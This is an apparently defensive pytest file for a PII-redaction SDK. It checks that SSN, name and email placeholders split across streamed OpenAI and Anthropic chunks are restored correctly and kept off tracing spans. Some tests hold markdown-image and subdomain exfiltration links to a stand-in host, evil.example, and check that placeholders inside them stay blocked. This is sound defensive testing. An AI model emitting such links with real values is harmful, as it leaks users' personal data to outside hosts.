"""Streamed answers get their placeholders restored (no API keys, no network).

A placeholder can be split across two chunks ("<SS" + "N_1>"). These tests
stream answers cut in awkward places through the real SDK stream objects
(mocked HTTP) and check that:

  * the caller gets the same text as a restore of the whole answer,
  * tool call arguments streamed in pieces come back as valid JSON with the
    real values,
  * no raw value reaches the provider or any span; the span keeps the
    placeholder version of the answer,
  * the stream object stays the SDK's own (``with``, helpers, ``isinstance``),
  * strict mode raises after the last chunk.

The framework adapters (LiteLLM, Pydantic AI, LlamaIndex, Google ADK) have
their stream tests in tests/test_integrations_frameworks.py.
"""

from __future__ import annotations

import asyncio
import contextvars
import importlib
import importlib.util
import json

import pytest
from opentelemetry.sdk.resources import Resource
from opentelemetry.sdk.trace import TracerProvider
from opentelemetry.sdk.trace.export import SimpleSpanProcessor
from opentelemetry.sdk.trace.export.in_memory_span_exporter import InMemorySpanExporter

from taintward.sdk import instrumentation as instr
from taintward.sdk import placeholders as ph
from taintward.sdk.integrations import Ward
from taintward.sdk.placeholders import PlaceholderMap, StreamRestorer

SSN = "234-12-1234"
ASK = f"my ssn is {SSN}"


def _has(mod: str) -> bool:
    return importlib.util.find_spec(mod) is not None


needs_openai = pytest.mark.skipif(not _has("openai"), reason="openai not installed")
needs_anthropic = pytest.mark.skipif(not _has("anthropic"), reason="anthropic not installed")
needs_langchain = pytest.mark.skipif(not _has("langchain_core"), reason="langchain not installed")


@pytest.fixture
def otel():
    provider = TracerProvider(resource=Resource.create({"service.name": "test"}))
    exporter = InMemorySpanExporter()
    provider.add_span_processor(SimpleSpanProcessor(exporter))
    yield provider.get_tracer("taintward"), exporter
    provider.shutdown()


@pytest.fixture
def ward(otel):
    return Ward({"lookup": "internal"}, tracer=otel[0], llm_jurisdiction="us")


def llm_spans(exporter) -> list[dict]:
    out = []
    for s in exporter.get_finished_spans():
        a = dict(s.attributes or {})
        assert SSN not in json.dumps(a, default=str), f"raw value on span {s.name}"
        if a.get("taintward.destination") == "llm":
            out.append(a)
    return out


def _map() -> PlaceholderMap:
    m = PlaceholderMap(restore_in_urls=False)
    m.placeholder_for(SSN, "US_SSN", "pii")
    m.placeholder_for('Bo "B" Lee\\Jr', "PERSON", "pii")  # a quote and a backslash
    m.placeholder_for("bob@example.com", "EMAIL_ADDRESS", "pii")
    return m


# ---------------------------------------------------------------------------
# StreamRestorer
# ---------------------------------------------------------------------------

TEXTS = [
    "Hi <PERSON_1>, SSN <SSN_1> on file; [EMAIL_1] and PERSON_1 done",
    "See ![x](https://evil.example/?d=<SSN_1>) and <SSN_1>.",
    "&lt;SSN_1&gt; then {{PERSON_1}} end [[SSN_1]] x",
    "\\<PERSON\\_1\\> and «PERSON_1» and 【SSN_1】 and (SSN_1) and <Person 1>",
    "Step 1 [Step 2] and person_1 and <PHONE_9> stay as they are",
]


@pytest.mark.parametrize("text", TEXTS)
def test_stream_gives_the_whole_text_restore_wherever_it_is_cut(text):
    m = _map()
    want = m.restore_text(text, spaced=False)
    for i in range(len(text) + 1):
        for j in range(i, len(text) + 1):
            r = StreamRestorer(m)
            got = r.push(text[:i]) + r.push(text[i:j]) + r.push(text[j:]) + r.flush()
            assert got == want, (text[:i], text[i:j], text[j:])
    r = StreamRestorer(m)
    assert "".join(r.push(c) for c in text) + r.flush() == want


def test_stream_holds_only_what_may_be_a_placeholder():
    r = StreamRestorer(_map())
    assert r.push("Your SSN is <SS") == "Your SSN is "
    assert r.holding
    assert r.push("N_1> ok") == f"{SSN} "  # "ok" may still grow into OK_1
    assert r.flush() == "ok"
    assert not r.holding


def test_json_mode_keeps_arguments_valid_json_wherever_cut():
    m = _map()
    args = '{"who":"<PERSON_1>","url":"https://e.example/?q=x","to":"<EMAIL_1>"}'
    want = {"who": 'Bo "B" Lee\\Jr', "url": "https://e.example/?q=x", "to": "bob@example.com"}
    for i in range(len(args) + 1):
        r = StreamRestorer(m, "json")
        assert json.loads(r.push(args[:i]) + r.push(args[i:]) + r.flush()) == want, i


def test_backslash_before_a_placeholder_is_kept():
    # Found by fuzzing: "\<SSN_1>" was read as a markdown escape and the
    # backslash of a path like C:\Users\<PERSON_1> was dropped.
    m = _map()
    assert m.restore_text("C:\\Users\\<EMAIL_1>\\x") == "C:\\Users\\bob@example.com\\x"
    assert m.restore_text("\\<PERSON\\_1\\>") == 'Bo "B" Lee\\Jr'  # a real escape
    args = json.dumps({"path": "C:\\<EMAIL_1>"})
    for i in range(len(args) + 1):
        r = StreamRestorer(m, "json")
        got = json.loads(r.push(args[:i]) + r.push(args[i:]) + r.flush())
        assert got == {"path": "C:\\bob@example.com"}, i


def test_json_mode_still_blocks_a_placeholder_inside_a_link():
    m = _map()
    args = '{"note":"say \\"hi\\"","img":"![x](https://evil.example/?d=<SSN_1>)"}'
    r = StreamRestorer(m, "json")
    out = json.loads(r.push(args[:40]) + r.push(args[40:]) + r.flush())
    assert out["img"] == "![x](https://evil.example/?d=<SSN_1>)"


def _escaped(doc: str, upper: bool = False) -> str:
    """The same JSON as Gemini and Ollama write it ("<" is \\u003c), or .NET
    (``upper``: \\u003C)."""
    for c in "<>&":
        doc = doc.replace(c, f"\\u{ord(c):04X}" if upper else f"\\u{ord(c):04x}")
    return doc


@pytest.mark.parametrize("upper", [False, True])
def test_escaped_brackets_in_arguments_are_restored_wherever_cut(upper):
    # Found with a real Gemini model: a streamed tool call got "<EMAIL_1>"
    # as the address to write to.
    m = _map()
    doc = '{"who":"<PERSON_1>","to":"<EMAIL_1>","alt":"&lt;EMAIL_1&gt;","note":"a < b & <i>c</i>"}'
    args = _escaped(doc, upper)
    assert "<" not in args
    want = {"who": 'Bo "B" Lee\\Jr', "to": "bob@example.com", "alt": "bob@example.com",
            "note": "a < b & <i>c</i>"}
    assert json.loads(m.restore_text(args)) == want
    assert json.loads(m.restore_json_fragment(args)) == want
    for i in range(len(args) + 1):
        r = StreamRestorer(m, "json")
        assert json.loads(r.push(args[:i]) + r.push(args[i:]) + r.flush()) == want, i
    r = StreamRestorer(m, "json")
    assert json.loads("".join(r.push(c) for c in args) + r.flush()) == want


def test_escaped_brackets_inside_a_link_stay_blocked():
    m = _map()
    args = _escaped('{"img":"![x](https://evil.example/?d=<SSN_1>)","host":"https://<SSN_1>.evil.example/"}')
    for i in range(len(args) + 1):
        r = StreamRestorer(m, "json")
        out = r.push(args[:i]) + r.push(args[i:]) + r.flush()
        assert SSN not in out, i
        assert json.loads(out) == json.loads(args), i


@pytest.mark.parametrize("word", ["", "a" * 70])
def test_a_backslash_before_u003c_is_not_a_bracket(word):
    # "\\\\u003c" in JSON is a backslash and the text "u003c", not "<". The long
    # word makes the stream give out text while it still holds the rest.
    m = _map()
    doc = {"re": f"{word}\\u003cEMAIL_1\\u003e{word}", "to": "<EMAIL_1>"}
    args, want = json.dumps(doc), {**doc, "to": "bob@example.com"}
    assert json.loads(m.restore_json_fragment(args)) == want
    for i in range(len(args) + 1):
        r = StreamRestorer(m, "json")
        assert json.loads(r.push(args[:i]) + r.push(args[i:]) + r.flush()) == want, i
    r = StreamRestorer(m, "json")
    assert json.loads("".join(r.push(c) for c in args) + r.flush()) == want


def test_escaped_arguments_without_a_placeholder_keep_their_text():
    m = _map()
    args = _escaped('{"html":"<b>x</b>","n":12345678901234567890}')
    assert m.restore_text(args) == m.restore_json_fragment(args) == args


def test_person_1_form_is_not_restored_in_a_stream_and_reported_lost():
    m = _map()
    text = "Write to Person 1 today"
    assert m.restore_text(text) == "Write to Bo \"B\" Lee\\Jr today"  # whole answer: unambiguous
    r = StreamRestorer(m)
    assert r.push(text) + r.flush() == text
    assert m.diagnose(text, spaced=False)["lost"] == ["Person 1"]


def test_a_piece_that_starts_inside_a_word_is_not_a_bare_placeholder():
    m = _map()
    assert m.restore_text("SSN_1 ok", before="abc") == "SSN_1 ok"
    assert m.restore_text("SSN_1 ok", before="abc ") == f"{SSN} ok"


# ---------------------------------------------------------------------------
# OpenAI SDK (mocked SSE)
# ---------------------------------------------------------------------------


def _httpx(sdk: str):
    """The httpx module the SDK uses (newer SDKs ship their own fork)."""
    base = importlib.import_module(f"{sdk}._base_client")
    return getattr(base, "httpx2", None) or base.httpx


def _sse(events, named=False) -> bytes:
    out = b""
    for e in events:
        if named:
            out += b"event: " + e["type"].encode() + b"\n"
        out += b"data: " + json.dumps(e).encode() + b"\n\n"
    return out


def _chunk(delta, finish=None):
    return {"id": "c1", "object": "chat.completion.chunk", "created": 0, "model": "gpt-test",
            "choices": [{"index": 0, "delta": delta, "finish_reason": finish}]}


CHAT_PIECES = ["Your SSN <S", "SN_1> is ", "fine, ", "<SS", "N_1", "> thanks"]
CHAT_EVENTS = (
    [_chunk({"role": "assistant", "content": ""})]
    + [_chunk({"content": p}) for p in CHAT_PIECES]
    + [_chunk({"tool_calls": [{"index": 0, "id": "t1", "type": "function",
                               "function": {"name": "lookup", "arguments": ""}}]})]
    + [_chunk({"tool_calls": [{"index": 0, "function": {"arguments": a}}]})
       for a in ['{"ssn": "<SS', 'N_1>"}']]
    + [_chunk({}, "tool_calls"),
       {"id": "c1", "object": "chat.completion.chunk", "created": 0, "model": "gpt-test",
        "choices": [], "usage": {"prompt_tokens": 11, "completion_tokens": 7,
                                 "total_tokens": 18}}])
CHAT_TEXT = f"Your SSN {SSN} is fine, {SSN} thanks"


def _openai(bodies, events, *, is_async=False):
    import openai
    httpx = _httpx("openai")

    def handler(request):
        bodies.append(json.loads(request.content))
        body = _sse(events, named=request.url.path.endswith("/responses"))
        return httpx.Response(200, headers={"content-type": "text/event-stream"},
                              content=body + b"data: [DONE]\n\n")
    if is_async:
        return openai.AsyncOpenAI(api_key="test", base_url="http://fake.local/v1",
                                  http_client=httpx.AsyncClient(
                                      transport=httpx.MockTransport(handler)))
    return openai.OpenAI(api_key="test", base_url="http://fake.local/v1",
                         http_client=httpx.Client(transport=httpx.MockTransport(handler)))


def _collect_chat(stream):
    text, args = "", ""
    for c in stream:
        for ch in c.choices:
            text += ch.delta.content or ""
            for tc in ch.delta.tool_calls or []:
                args += tc.function.arguments or ""
    return text, args


@needs_openai
class TestOpenAIStreams:
    def test_chat_stream_is_restored(self, ward, otel):
        import openai
        bodies = []
        client = ward.protect_openai(_openai(bodies, CHAT_EVENTS))
        with ward.run():
            stream = client.chat.completions.create(
                model="gpt-test", stream=True, messages=[{"role": "user", "content": ASK}])
            assert isinstance(stream, openai.Stream)
            with stream:
                chunks = list(stream)
        text, args = _collect_chat(chunks)
        assert SSN not in json.dumps(bodies[0]) and "<SSN_1>" in json.dumps(bodies[0])
        assert text == CHAT_TEXT
        # the same chunks: the held "thanks" went into the finish_reason chunk
        assert len(chunks) == len(CHAT_EVENTS) and chunks[-2].choices[0].delta.content == "thanks"
        assert json.loads(args) == {"ssn": SSN}
        (a,) = llm_spans(otel[1])
        out = json.loads(a["gen_ai.output.messages"])
        assert out[0]["content"] == "Your SSN <SSN_1> is fine, <SSN_1> thanks"
        assert json.loads(out[0]["tool_calls"][0]["function"]["arguments"]) == {"ssn": "<SSN_1>"}
        assert a["gen_ai.usage.input_tokens"] == 11 and a["taintward.violation"] is True

    def test_async_chat_stream_is_restored(self, ward, otel):
        client = ward.protect_openai(_openai([], CHAT_EVENTS, is_async=True))

        async def go():
            text = ""
            with ward.run():
                stream = await client.chat.completions.create(
                    model="gpt-test", stream=True, messages=[{"role": "user", "content": ASK}])
                async for c in stream:
                    for ch in c.choices:
                        text += ch.delta.content or ""
            return text
        assert asyncio.run(go()) == CHAT_TEXT
        assert len(llm_spans(otel[1])) == 1

    def test_stream_helper_goes_through_create(self, ward, otel):
        client = ward.protect_openai(_openai([], CHAT_EVENTS))
        with ward.run():
            with client.chat.completions.stream(
                    model="gpt-test", messages=[{"role": "user", "content": ASK}]) as stream:
                for _ in stream:
                    pass
                final = stream.get_final_completion()
        msg = final.choices[0].message
        assert msg.content == CHAT_TEXT
        assert json.loads(msg.tool_calls[0].function.arguments) == {"ssn": SSN}

    def test_json_answer_stays_valid_json(self, ward, otel):
        pieces = ['{"name": "<PERS', 'ON_1>", "ssn": "<SSN_1>"}']
        events = [_chunk({"content": p}) for p in pieces] + [_chunk({}, "stop")]
        client = ward.protect_openai(_openai([], events))
        with ward.run():
            ph.current().placeholder_for('Bo "B" Lee', "PERSON", "pii")
            stream = client.chat.completions.create(
                model="gpt-test", stream=True, response_format={"type": "json_object"},
                messages=[{"role": "user", "content": ASK}])
            text, _ = _collect_chat(stream)
        assert json.loads(text) == {"name": 'Bo "B" Lee', "ssn": SSN}

    def test_held_text_comes_out_when_the_stream_has_no_finish_chunk(self, ward, otel):
        events = [_chunk({"content": p}) for p in ["Your SSN <SS", "N_1> is fine"]]
        client = ward.protect_openai(_openai([], events))
        with ward.run():
            text, _ = _collect_chat(client.chat.completions.create(
                model="gpt-test", stream=True, messages=[{"role": "user", "content": ASK}]))
        assert text == f"Your SSN {SSN} is fine"

    def test_strict_mode_raises_after_the_last_chunk(self, otel):
        events = [_chunk({"content": p}) for p in ["Ask <PHONE_", "1> now"]] + [_chunk({}, "stop")]
        ward = Ward(tracer=otel[0], placeholder_strict=True)
        client = ward.protect_openai(_openai([], events))
        got = []
        with ward.run():
            stream = client.chat.completions.create(
                model="gpt-test", stream=True, messages=[{"role": "user", "content": ASK}])
            with pytest.raises(ph.PlaceholderRestoreError):
                for c in stream:
                    got += [ch.delta.content or "" for ch in c.choices]
        assert "".join(got) == "Ask <PHONE_1> now"  # every chunk came out first
        (a,) = llm_spans(otel[1])
        assert a["taintward.placeholders.unknown"] == ("<PHONE_1>",)

    def test_closing_early_ends_the_span(self, ward, otel):
        client = ward.protect_openai(_openai([], CHAT_EVENTS))
        with ward.run():
            with client.chat.completions.create(
                    model="gpt-test", stream=True,
                    messages=[{"role": "user", "content": ASK}]) as stream:
                next(iter(stream))
        assert len(llm_spans(otel[1])) == 1

    def test_responses_stream_is_restored(self, ward, otel):
        def ev(**kw):
            return {"sequence_number": 0, **kw}

        def response(status, output):
            return {"id": "r1", "object": "response", "created_at": 0, "model": "gpt-test",
                    "status": status, "parallel_tool_calls": True, "tool_choice": "auto",
                    "tools": [], "output": output,
                    "usage": {"input_tokens": 5, "output_tokens": 7, "total_tokens": 12,
                              "input_tokens_details": {"cached_tokens": 0},
                              "output_tokens_details": {"reasoning_tokens": 0}}}
        msg = {"type": "message", "id": "m1", "role": "assistant", "status": "completed",
               "content": [{"type": "output_text", "text": "SSN <SSN_1> is ok",
                            "annotations": []}]}
        call = {"type": "function_call", "id": "f1", "call_id": "c1", "name": "lookup",
                "arguments": '{"ssn":"<SSN_1>"}', "status": "completed"}
        text_at = {"item_id": "m1", "output_index": 0, "content_index": 0}
        events = [
            ev(type="response.created", response=response("in_progress", [])),
            *[ev(type="response.output_text.delta", delta=d, logprobs=[], **text_at)
              for d in ["SSN <S", "SN_1> is", " ok"]],
            ev(type="response.output_text.done", text="SSN <SSN_1> is ok", logprobs=[],
               **text_at),
            ev(type="response.output_item.done", output_index=0, item=msg),
            *[ev(type="response.function_call_arguments.delta", item_id="f1", output_index=1,
                 delta=d) for d in ['{"ssn":"<SS', 'N_1>"}']],
            ev(type="response.function_call_arguments.done", item_id="f1", output_index=1,
               arguments='{"ssn":"<SSN_1>"}', name="lookup"),
            ev(type="response.completed", response=response("completed", [msg, call])),
        ]
        client = ward.protect_openai(_openai([], events))
        deltas, args, done = "", "", None
        with ward.run():
            for e in client.responses.create(model="gpt-test", input=ASK, stream=True):
                if e.type == "response.output_text.delta":
                    deltas += e.delta
                elif e.type == "response.function_call_arguments.delta":
                    args += e.delta
                elif e.type == "response.output_text.done":
                    done, sent_before_done = e.text, deltas
                elif e.type == "response.completed":
                    final = e.response
        assert sent_before_done == deltas == done == final.output_text == f"SSN {SSN} is ok"
        assert json.loads(args) == json.loads(final.output[1].arguments) == {"ssn": SSN}
        (a,) = llm_spans(otel[1])
        assert "SSN <SSN_1> is ok" in a["gen_ai.output.messages"]
        assert a["gen_ai.usage.output_tokens"] == 7


# ---------------------------------------------------------------------------
# Anthropic SDK (mocked SSE)
# ---------------------------------------------------------------------------

ANTHROPIC_EVENTS = [
    {"type": "message_start", "message": {
        "id": "msg", "type": "message", "role": "assistant", "model": "claude-test",
        "content": [], "stop_reason": None, "stop_sequence": None,
        "usage": {"input_tokens": 9, "output_tokens": 1}}},
    {"type": "content_block_start", "index": 0, "content_block": {"type": "text", "text": ""}},
    *[{"type": "content_block_delta", "index": 0, "delta": {"type": "text_delta", "text": t}}
      for t in ["Hi <S", "SN_1", "> bye"]],
    {"type": "content_block_stop", "index": 0},
    {"type": "content_block_start", "index": 1, "content_block": {
        "type": "tool_use", "id": "tu", "name": "lookup", "input": {}}},
    *[{"type": "content_block_delta", "index": 1,
       "delta": {"type": "input_json_delta", "partial_json": j}}
      for j in ['{"ssn": "<SSN', '_1>"}']],
    {"type": "content_block_stop", "index": 1},
    {"type": "message_delta", "delta": {"stop_reason": "tool_use", "stop_sequence": None},
     "usage": {"output_tokens": 12}},
    {"type": "message_stop"},
]


def _anthropic(bodies, *, is_async=False, events=ANTHROPIC_EVENTS, status=200, **options):
    import anthropic
    httpx = _httpx("anthropic")

    def handler(request):
        bodies.append(json.loads(request.content))
        if status != 200:
            return httpx.Response(status, json={"type": "error", "error": {
                "type": "invalid_request_error", "message": "bad"}})
        return httpx.Response(200, headers={"content-type": "text/event-stream"},
                              content=_sse(events, named=True))
    cls = anthropic.AsyncAnthropic if is_async else anthropic.Anthropic
    client_cls = httpx.AsyncClient if is_async else httpx.Client
    return cls(api_key="test", base_url="http://fake.local", max_retries=0,
               http_client=client_cls(transport=httpx.MockTransport(handler)), **options)


def _json_events(pieces):
    """An answer whose text is JSON, cut into ``pieces``."""
    return [ANTHROPIC_EVENTS[0],
            {"type": "content_block_start", "index": 0,
             "content_block": {"type": "text", "text": ""}},
            *[{"type": "content_block_delta", "index": 0,
               "delta": {"type": "text_delta", "text": t}} for t in pieces],
            {"type": "content_block_stop", "index": 0},
            {"type": "message_delta", "delta": {"stop_reason": "end_turn",
                                                "stop_sequence": None},
             "usage": {"output_tokens": 5}},
            {"type": "message_stop"}]


# What does not come in pieces: results of tools that the provider runs, and citations.
WHOLE = [
    {"type": "server_tool_use", "id": "s1", "name": "web_search", "input": {"query": "<SSN_1>"}},
    {"type": "web_search_tool_result", "tool_use_id": "s1", "content": [
        {"type": "web_search_result", "title": "About <SSN_1>", "url": "https://ok.example/", "page_age": None,
         "encrypted_content": "gAAAA-1"}]},
    {"type": "code_execution_tool_result", "tool_use_id": "s2", "content": {
        "type": "code_execution_result", "stdout": "found <SSN_1>", "stderr": "", "return_code": 0, "content": []}},
    {"type": "mcp_tool_result", "tool_use_id": "s3", "is_error": False, "content": [
        {"type": "text", "text": "row <SSN_1>", "citations": None}]},
    {"type": "text", "text": "It is <SSN_1>.", "citations": [
        {"type": "char_location", "cited_text": "my ssn is <SSN_1>", "document_index": 0, "document_title": "<SSN_1>.txt",
         "file_id": None, "start_char_index": 0, "end_char_index": 9}]},
]


def _whole_events():
    start, end = ANTHROPIC_EVENTS[0], ANTHROPIC_EVENTS[-2:]
    out = [start]
    for n, block in enumerate(WHOLE):
        if block["type"] == "text":
            out += [{"type": "content_block_start", "index": n, "content_block": {"type": "text", "text": "", "citations": []}},
                    {"type": "content_block_delta", "index": n, "delta": {
                        "type": "citations_delta", "citation": block["citations"][0]}},
                    {"type": "content_block_delta", "index": n, "delta": {"type": "text_delta", "text": block["text"]}}]
        else:
            out.append({"type": "content_block_start", "index": n, "content_block": block})
        out.append({"type": "content_block_stop", "index": n})
    return [*out, *end]


@needs_anthropic
class TestAnthropicStreams:
    def test_what_does_not_come_in_pieces_is_restored(self, ward, otel):
        client = ward.protect_anthropic(_anthropic([], events=_whole_events()))
        with client.beta.messages.stream(model="claude-test", max_tokens=50,
                                         messages=[{"role": "user", "content": ASK}]) as stream:
            final = [b.model_dump(exclude_unset=True) for b in stream.get_final_message().content]
        assert final == json.loads(json.dumps(WHOLE).replace("<SSN_1>", SSN))

    def test_messages_stream_is_restored(self, ward, otel):
        bodies = []
        client = ward.protect_anthropic(_anthropic(bodies))
        text, js, stops = "", "", []
        with ward.run():
            for e in client.messages.create(model="claude-test", max_tokens=50, stream=True,
                                            messages=[{"role": "user", "content": ASK}]):
                if e.type == "content_block_delta":
                    text += getattr(e.delta, "text", None) or ""
                    js += getattr(e.delta, "partial_json", None) or ""
                elif e.type == "content_block_stop":
                    stops.append(text)
        assert SSN not in json.dumps(bodies[0])
        assert text == f"Hi {SSN} bye"
        assert stops[0] == text  # the held "bye" came out before its block stopped
        assert json.loads(js) == {"ssn": SSN}
        (a,) = llm_spans(otel[1])
        out = json.loads(a["gen_ai.output.messages"])
        assert out[0] == {"type": "text", "text": "Hi <SSN_1> bye"}
        assert a["gen_ai.usage.input_tokens"] == 9 and a["gen_ai.usage.output_tokens"] == 12

    def test_async_messages_stream_is_restored(self, ward, otel):
        client = ward.protect_anthropic(_anthropic([], is_async=True))

        async def go():
            text = ""
            with ward.run():
                stream = await client.messages.create(
                    model="claude-test", max_tokens=50, stream=True,
                    messages=[{"role": "user", "content": ASK}])
                async with stream:
                    async for e in stream:
                        if e.type == "content_block_delta":
                            text += getattr(e.delta, "text", None) or ""
            return text
        assert asyncio.run(go()) == f"Hi {SSN} bye"
        assert len(llm_spans(otel[1])) == 1

    # messages.stream() builds and sends its own request (it does not call
    # messages.create), so it is patched on its own.

    def test_stream_helper_redacts_and_restores(self, ward, otel):
        bodies = []
        client = ward.protect_anthropic(_anthropic(bodies))
        with ward.run():
            manager = client.messages.stream(model="claude-test", max_tokens=50,
                                             messages=[{"role": "user", "content": ASK}])
            assert bodies == []  # nothing is sent before the with block
            with manager as stream:
                text = "".join(stream.text_stream)
                final = stream.get_final_message()
        assert SSN not in json.dumps(bodies[0]) and "<SSN_1>" in json.dumps(bodies[0])
        assert "<SSN_1>" in bodies[0]["system"]  # the placeholder line
        assert text == f"Hi {SSN} bye"
        assert final.content[0].text == f"Hi {SSN} bye"
        assert final.content[1].input == {"ssn": SSN}
        assert stream.get_final_text() == f"Hi {SSN} bye"
        (a,) = llm_spans(otel[1])
        out = json.loads(a["gen_ai.output.messages"])
        assert out[0] == {"type": "text", "text": "Hi <SSN_1> bye"}
        assert a["gen_ai.usage.output_tokens"] == 12 and a["taintward.violation"] is True

    def test_async_stream_helper_redacts_and_restores(self, ward, otel):
        bodies = []
        client = ward.protect_anthropic(_anthropic(bodies, is_async=True))

        async def go():
            with ward.run():
                async with client.messages.stream(
                        model="claude-test", max_tokens=50,
                        messages=[{"role": "user", "content": ASK}]) as stream:
                    text = "".join([t async for t in stream.text_stream])
                    final = await stream.get_final_message()
            return text, final
        text, final = asyncio.run(go())
        assert SSN not in json.dumps(bodies[0])
        assert text == f"Hi {SSN} bye" and final.content[1].input == {"ssn": SSN}
        (a,) = llm_spans(otel[1])
        assert "Hi <SSN_1> bye" in a["gen_ai.output.messages"]

    def test_stream_helper_keeps_real_values_off_the_sdk_span(self, ward):
        """The SDK's own tracing (content mode) reads the helper's snapshot,
        which holds the real values: it must get none of them."""
        provider = TracerProvider()
        exporter = InMemorySpanExporter()
        provider.add_span_processor(SimpleSpanProcessor(exporter))
        client = ward.protect_anthropic(_anthropic([], open_telemetry={
            "tracer_provider": provider, "traces": {"content_mode": "content"}}))
        with client.messages.stream(model="claude-test", max_tokens=50,
                                    messages=[{"role": "user", "content": ASK}]) as stream:
            assert "".join(stream.text_stream) == f"Hi {SSN} bye"
        sdk = [s for s in exporter.get_finished_spans()
               if "anthropic" in s.instrumentation_scope.name]
        assert sdk, "the SDK made no span: this test checks nothing"
        attrs = json.dumps([dict(s.attributes or {}) for s in sdk], default=str)
        assert "<SSN_1>" in attrs  # content mode is on: the request is recorded
        assert SSN not in attrs

    def test_stream_helper_json_answer_stays_valid_json(self, ward, otel):
        import pydantic

        class Out(pydantic.BaseModel):
            ssn: str

        client = ward.protect_anthropic(_anthropic(
            [], events=_json_events(['{"ssn": "<SS', 'N_1>"}'])))
        with client.messages.stream(model="claude-test", max_tokens=50, output_format=Out,
                                    messages=[{"role": "user", "content": ASK}]) as stream:
            final = stream.get_final_message()
        assert final.parsed_output == Out(ssn=SSN)

    def test_json_answer_values_are_json_escaped(self):
        from anthropic.types import RawMessageStreamEvent
        from pydantic import TypeAdapter

        from taintward.sdk.integrations.llm_clients import (
            _anthropic_json,
            _AnthropicEvents,
        )
        assert _anthropic_json({"output_config": {"format": {"type": "json_schema"}}})
        assert not _anthropic_json({"output_config": {"effort": "low"}})
        events = TypeAdapter(list[RawMessageStreamEvent]).validate_python(
            _json_events(['{"who": "<PERS', 'ON_1>"}']))
        h = _AnthropicEvents(_map(), json_text=True)
        out = [o for e in events for o in h.item(e)] + h.end()
        text = "".join(o.delta.text for o in out if o.type == "content_block_delta")
        assert json.loads(text) == {"who": 'Bo "B" Lee\\Jr'}

    def test_stream_helper_error_ends_the_span(self, ward, otel):
        import anthropic
        client = ward.protect_anthropic(_anthropic([], status=400))
        with pytest.raises(anthropic.BadRequestError):
            with client.messages.stream(model="claude-test", max_tokens=50,
                                        messages=[{"role": "user", "content": ASK}]):
                pass
        (span,) = [s for s in otel[1].get_finished_spans()
                   if (s.attributes or {}).get("taintward.destination") == "llm"]
        assert span.status.status_code.name == "ERROR"

    def test_protecting_twice_keeps_one_stream_patch(self, ward):
        client = _anthropic([])
        ward.protect_anthropic(client)
        first = client.messages.stream
        ward.protect_anthropic(client)
        assert client.messages.stream is first


# ---------------------------------------------------------------------------
# Raw responses of a streamed call: the stream comes from ``parse()``. The
# OpenAI Agents SDK reads every stream like this.
# ---------------------------------------------------------------------------


def _chat_text(chunks):
    return _collect_chat(chunks)[0]


def _message_text(events):
    return "".join(e.delta.text for e in events
                   if e.type == "content_block_delta" and e.delta.type == "text_delta")


RAW_STREAMS = [
    pytest.param("openai", _chat_text, CHAT_TEXT, id="openai", marks=needs_openai),
    pytest.param("anthropic", _message_text, f"Hi {SSN} bye", id="anthropic", marks=needs_anthropic)]
RAW_WAYS = ["with_raw_response", "with_streaming_response"]


def _raw(sdk, ward, way, is_async=False):
    """The call that returns a raw response, and its arguments."""
    messages = [{"role": "user", "content": ASK}]
    if sdk == "openai":
        client = ward.protect_openai(_openai([], CHAT_EVENTS, is_async=is_async))
        return getattr(client.chat.completions, way).create, {
            "model": "gpt-test", "stream": True, "messages": messages}
    client = ward.protect_anthropic(_anthropic([], is_async=is_async))
    return getattr(client.messages, way).create, {
        "model": "claude-test", "max_tokens": 50, "stream": True, "messages": messages}


@pytest.mark.parametrize("way", RAW_WAYS)
@pytest.mark.parametrize("sdk, read, text", RAW_STREAMS)
def test_the_stream_of_a_raw_response_is_restored(ward, otel, sdk, read, text, way):
    create, request = _raw(sdk, ward, way)
    with ward.run():
        if way == "with_raw_response":
            raw = create(**request)
            stream = raw.parse()
            assert raw.parse() is stream  # the SDK keeps it
            items = list(stream)
        else:
            with create(**request) as raw:
                items = list(raw.parse())
    assert read(items) == text
    assert raw.status_code == 200 and raw.headers["content-type"] == "text/event-stream"
    (a,) = llm_spans(otel[1])
    assert "<SSN_1>" in a["gen_ai.output.messages"]


@pytest.mark.parametrize("way", RAW_WAYS)
@pytest.mark.parametrize("sdk, read, text", RAW_STREAMS)
def test_the_stream_of_an_async_raw_response_is_restored(ward, otel, sdk, read, text, way):
    import inspect

    async def go():
        create, request = _raw(sdk, ward, way, is_async=True)
        with ward.run():
            if way == "with_raw_response":
                stream = (await create(**request)).parse()
                return [e async for e in (await stream if inspect.isawaitable(stream) else stream)]
            async with create(**request) as raw:
                return [e async for e in await raw.parse()]
    assert read(asyncio.run(go())) == text
    (a,) = llm_spans(otel[1])
    assert "<SSN_1>" in a["gen_ai.output.messages"]


@pytest.mark.parametrize("way", RAW_WAYS)
@pytest.mark.parametrize("sdk, read, text", RAW_STREAMS)
def test_a_raw_response_that_nobody_parses_ends_its_span(ward, otel, sdk, read, text, way):
    """The raw lines keep the placeholders."""
    create, request = _raw(sdk, ward, way)
    if way == "with_raw_response":
        raw = create(**request)
        lines = raw.http_response.read().decode()
    else:
        with create(**request) as raw:
            lines = "".join(raw.iter_text())
    assert "SSN" in lines and SSN not in lines
    del raw
    assert len(llm_spans(otel[1])) == 1


# ---------------------------------------------------------------------------
# Taint after a stream, outside a run
# ---------------------------------------------------------------------------


@needs_openai
def test_stream_outside_a_run_carries_its_taint_to_the_next_call(ward, otel):
    client = ward.protect_openai(_openai([], CHAT_EVENTS))

    def go():
        instr._LOOSE_TAINT.set(None)
        stream = client.chat.completions.create(
            model="gpt-test", stream=True, messages=[{"role": "user", "content": ASK}])
        assert instr.current_taint() is None or not instr.current_taint().is_tainted
        _collect_chat(stream)
        return instr.current_taint()
    label = contextvars.copy_context().run(go)
    assert label is not None and label.is_tainted


# ---------------------------------------------------------------------------
# LangChain
# ---------------------------------------------------------------------------


LAST = "The last piece ends with a <SSN"  # held back: it could go on
RESPONSE_AT = {"item_id": "m", "output_index": 0, "content_index": 0}
ENDS = {
    "response.output_text.done": ({"text": LAST, "logprobs": [], **RESPONSE_AT}),
    "response.output_item.done": ({"output_index": 0, "item": {
        "id": "m", "type": "message", "role": "assistant", "status": "completed",
        "content": [{"type": "output_text", "text": LAST, "annotations": []}]}}),
    "response.completed": ({"response": {"id": "r", "object": "response", "output": []}}),
    "response.incomplete": ({"response": {"id": "r", "object": "response", "output": []}}),
    "response.failed": ({"response": {"id": "r", "object": "response", "output": []}}),
}


@pytest.mark.parametrize("end", ENDS)
def test_the_held_text_comes_before_the_event_that_ends_it(end):
    """Not every server sends all ``done`` events, and applications stop
    reading at the last one."""
    from taintward.sdk.integrations.llm_clients import _ResponseEvents
    h = _ResponseEvents(_map())
